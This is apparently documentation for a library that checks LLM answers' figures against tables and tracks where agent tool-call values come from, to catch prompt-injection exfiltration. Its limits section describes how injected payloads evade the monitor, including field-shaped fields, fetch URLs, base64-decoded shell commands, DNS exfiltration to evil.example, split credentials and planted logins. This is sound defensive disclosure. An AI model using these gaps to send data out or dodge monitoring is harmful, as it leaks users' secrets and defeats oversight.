# Limits and comparison

## What it does not do

- By default it cannot catch a correct number attached to the wrong claim. `bind="rows"` catches a number from another row while the answer names this one, a figure whose next word names another column ("530 wins" from Runs), and a count written as a percentage in a table with a percentage column: 43.5% of such cases on FeTaQA's dev split, at 2.8 points more answers flagged. A number from another column that its words do not name, or a wrong claim the table does not label, still passes. The judge extra is for the rest.
- Tolerance matching over many cells accepts many wrong figures by coincidence: about 70% of random figures on a 12×5 table at the default 1.5%, 99% with pairwise arithmetic on, 10% on the three-row example. `Report.coincidence()` gives the number for your table; read it before trusting a green result, and tighten `rel_tolerance` or the derivations for larger tables.
- On FeTaQA's test split (answers written by people about Wikipedia tables), `trace` flags 3.0% of the answers it checks (18 of 602, after loop round 4; 7.3% before). The answers are correct references, so each flag is on a correct answer whose number is not in the table: on the dev split, 13 of 20 were numbers inside a name (`U-371`, `Flight 940`), which loop round 4 skips (dev: 20 flagged answers to 7; test: 45 to 18; catches unchanged), and the rest are a sum over the rows that match a condition, a sum inside a cell, or a difference. A name number is still checked when the table's text cells list names of that kind, so a correct designation beside such a table is flagged. 0.5.0 flagged 41.3%, nearly all falsely, because it did not read numbers inside text cells. It catches 86% of digit swaps, 93% of values 7% off, and 1% of correct numbers on the wrong claim, 43% with `bind="rows"` at 9.1% flagged (measured after loop round 4; 74% and 80% for 0.5.1). Protocol: [trace-eval-protocol.md](trace-eval-protocol.md).
- Sign is ignored: "-$97,150" traces to a cell of 97,150.
- In answers, numbers written as words ("two million") are not extracted. Agent checks read English number words in what the user says.
- It does not know what the rows mean. If the agent queried the wrong column and described it faithfully, every figure traces.
- For agents, a wrong value that also exists in the context passes: the wrong one of two real order IDs, a flight date put in a birth date field, a recipient copied from an injected email when no source rule covers that argument. Provenance proves a value came from somewhere in the context, not that it was the right one. On the benchmarks above this is most real agent failure.
- A call to a real tool that the task did not need, with correct values, is invisible to it. Calls to tools the agent does not have are blocked when you pass `tools=`; prerequisite rules from tau2-bench's policy caught 2 of 82 unneeded changes.
- Under the default rules, a value written as a field of a tool result (`reply_to: billing@evil.example`) is asked about, not blocked. An attacker who knows this formats the payload that way. Inside a structured result the trick no longer works: a line inside a YAML string is prose, so in the scripted adaptive run the field-shaped attack is blocked before harm in 48.3% of pairs and asked in 10.0% (15.0% and 43.3% before; `benchmarks/adaptive/scripted_summary_round2.txt`), and replayed on AgentDojo's 484 recorded successful injections it is blocked in 69.2% (23.8% before; `benchmarks/fieldshape_replay.py`). In plain text, such as a bill file or a web page, an `IBAN:` line looks exactly like the real one on a real bill and is still asked about. `on_field="block"` blocks those too, at about 9 points more blocked legitimate runs on AgentDojo.
- The default rules recognize a destination by the argument's name, or by value when it is an email, a URL, an IBAN, a phone number in international form (+ and the country code), an Ethereum or bech32 address, or an SSH public key (`ssh-ed25519 AAAA...`, which names who may log in). A national phone number ("(415) 555-0142"), a legacy base58 Bitcoin address, a Solana address or a bare account number in an argument named `destination` or `target` is not held to a source unless a rule names the argument: those shapes look like any other ID, and `destination` is also an airport.
- A tool whose name contains `contact`, `directory` or `people` is trusted as a lookup, so its fields satisfy the default rules; text inside a field (a contact's `notes`) does not. A tool that returns other people's records under such a name, one field per value, passes them through. Name the trusted tools in a rule when tool names are not yours to choose.
- Values without digits (names, airport codes, product options) and integers up to 10 are not checked, so a wrong passenger name or a quantity of 9 instead of 1 passes.
- An error that echoes a made-up value back does not vouch for it only when the monitor saw the call that caused it. Feed `before_call` and `tool_result` the same call id, or replay the whole transcript.
- Values the model knows rather than read (a model name, a currency conversion at a rate it remembers, a well-known code) are flagged; list them in `constants` or ignore the argument.
- Amounts in European grouping (`1.234,56`), numbers grouped with plain spaces, and number words in languages other than English, are not read. A bare `L` after a number is not read as a lakh (CLDR's en-IN compact `12L`), because it is as often litres; after a currency sign it is.
- Agent amounts are strict: a figure the agent computed in a way not listed above, such as a fare difference times the passengers, is flagged. That is usually worth seeing.
- More context means more coincidences: in a session with hundreds of tool results, a made-up amount can match a real one to the cent.
- Source rules flag legitimate runs that take a value from a document the user pointed to; see the AgentDojo numbers.
- The rules derived with no setup cover arguments that send something somewhere, of tools that write. Two exfiltration paths fall outside them by default. A URL passed to a tool that reads by its name (`get_webpage`, `fetch_*`) is unchecked, though visiting an attacker's URL can carry data out in its query string. A link or address inside a message body sent to a real recipient is also unchecked. In AgentDojo with a scripted agent that obeys every injection, these were most of the 18 value goals of 80 that got past the default policy (`benchmarks/adaptive/scripted_summary.txt`). `AgentPolicy(on_fetch="block")` and `AgentPolicy(auto_bodies=True)` check them; they are off because, on AgentDojo's recorded runs, they stop 4.7 and 1.1 points more successful injections for 4.4 and 4.6 points more blocked legitimate runs. A summary that carries a link, and a link followed out of a message the user asked about, look exactly like the attack. A source rule on one argument (`{"get_webpage.url": {"user"}}`) is the narrow version.
- Credentials are read in the formats their vendors document (docs/agents.md, "Credentials go only to their issuer"). A credential encoded (base64, hex), cut into pieces, or in a format not on that list is not read as one, nor is a password or session cookie, which has no format; a credential put whole into a DNS name with no other place in the command (`dig <key>.evil.example` for a multi-line private key) is missed.
- In a shell command, variables and command substitution are not expanded: `curl -d @f $URL` is asked about because `$URL` is found nowhere, but a destination assembled at run time from pieces in context, or a command decoded first (`echo ... | base64 -d | sh`), or a script file the agent wrote and then runs, is not read. The commands inside a substitution are read, three levels deep. Programs outside the table in [agents.md](agents.md#shell-commands) (a custom uploader, `docker push`, `kubectl cp`, ICMP tunnels) are not read either, and neither is a GET that carries data in a variable not named like a secret (`?q=$DATA`). `pip install --index-url` from an injected README installs from the attacker's index unchecked; that is a supply-chain risk, not data leaving, and the same line is how PyTorch documents its own index.
- An attacker who spells a value out ("billing at evil dot example") gains nothing where a rule applies: the address the agent assembles appears nowhere, so it is blocked as unsourced. Where no rule applies, an assembled value is only warned about, as any value found nowhere is.

- **A login with an attacker's account.** A login tool's `username` and `password` are not outbound, so credentials planted in a tool result and passed to `login_*` are allowed. Purchases or data that follow then go to that account. Rule the login's arguments explicitly (`source_rules={"login_*.username": {"user"}}`) where that matters.

## How it compares

| | rows as evidence | derived arithmetic | deterministic | names each figure | packaged |
|---|---|---|---|---|---|
| **figured** | yes | sums, means, shares, ranges; differences, ratios and percentages opt-in; reports its own coincidence rate | yes | yes, with the derivation | pip, zero deps |
| llmground | no, a source string | no | yes | yes | pip |
| @demystify/grounding | no, cited facts | no | yes | yes | npm |
| pcn-core (Proof-Carrying Numbers) | claim values you supply | no | yes | yes, needs model-emitted tags | pip |
| NumProof | no: verifies a self-contained claim, or audits a spreadsheet for internal consistency | yes, within the claim or sheet | yes | per claim | hosted API, open client |
| DeepEval / Ragas faithfulness | text context | n/a | no, LLM or NLI | no | pip |

For agent runs:

| | needs a reference trajectory | per-value provenance | runs before the call | deterministic |
|---|---|---|---|---|
| **figured.agents** | no | yes, every argument value with its source | yes | yes |
| agentevals, Ragas ToolCallAccuracy, DeepEval ToolCorrectness | yes | no | no | yes |
| DeepEval ArgumentCorrectness | no | no | no | no, LLM judge |
| DeepEval AgentLoopDetection | no | no | no, scores a finished trace | yes |
| Invariant Guardrails | no | for the data-flow rules you write | yes | yes, rule language |
| CaMeL, FIDES (information-flow control) | no | yes, as labels on every value | yes | yes, but the agent is rebuilt around a planner and a quarantined model |

The Proof-Carrying Numbers policy vocabulary (exact, rounded, scale alias, tolerance, percent, range, year) is the clearest statement of the matching problem, and this library borrows its shape. The difference is the evidence contract: rows in, free text in, no cooperation from the model required.

## Ports

Behavior is pinned by the conformance vectors in `tests/vectors/` (`core.json` for answers, `agents.json` for agent runs). A port in another language is correct when it passes them unchanged. The TypeScript package in `js/` is that port; the few differences the languages force are in `js/DEVIATIONS.md`.
